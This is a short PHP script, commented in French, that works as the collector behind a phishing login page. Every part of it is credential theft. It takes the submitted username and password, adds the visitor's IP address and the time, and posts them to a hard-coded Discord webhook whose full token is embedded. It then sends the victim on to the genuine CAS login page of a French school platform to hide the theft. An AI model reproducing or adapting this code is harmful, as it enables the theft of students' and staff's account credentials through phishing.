<?php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // Récupération des données POST
    $username = isset($_POST['username']) ? $_POST['username'] : '';
    $password = isset($_POST['password']) ? $_POST['password'] : '';

    // Recupération de l'adresse IP de la personne connectée (on suppose que ce script est exécuté sur un serveur web qui peut fournir cet information)
    $clientIp = $_SERVER['REMOTE_ADDR'];

    // URL de votre Webhook Discord
    $webhookUrl = "https://discord.com/api/webhooks/1470413586927980729/mik3UGVJApGF0edxE9qfWWnlbXWrd2dpqw6IM1u2KCDkiNl7JJXyIyKtnvFHXZG5HIP7";

    // Construction du message à envoyer
    $entry = "*-------------------------------------------*";
    $entry = "***🚨 Nouvelle connexion:***\n\n";
    $entry .= "Identifiant: {$username}\n";
    $entry .= "mot de passe: {$password}\n";
    $entry .= "\n";
    $entry .= "IP: {$clientIp}\n";
    $entry .= "date: " . date('Y-m-d H:i') . "\n"; // On retire les secondes pour éviter le débordement

    // Initialisation et exécution de cURL pour l'envoi de la requête POST à Discord
    $ch = curl_init($webhookUrl);
    curl_setopt($ch, CURLOPT_CUSTOMREQUEST, "POST");
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query(array('content' => $entry)));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);

    // Exécution de la requête et récupération de la réponse
    $response = curl_exec($ch);
    curl_close($ch);

    header('Location: https://cas.eclat-bfc.fr/login?service=https%3A%2F%2Fwww.eclat-bfc.fr%2Fsg.do%3FPROC%3DPAGE_ACCUEIL');
    exit;
} else {
    // Si ce n'est pas une requête POST, rediriger vers Google.
    header('Location: https://cas.eclat-bfc.fr/login?service=https%3A%2F%2Fwww.eclat-bfc.fr%2Fsg.do%3FPROC%3DPAGE_ACCUEIL');
    exit;
}
?>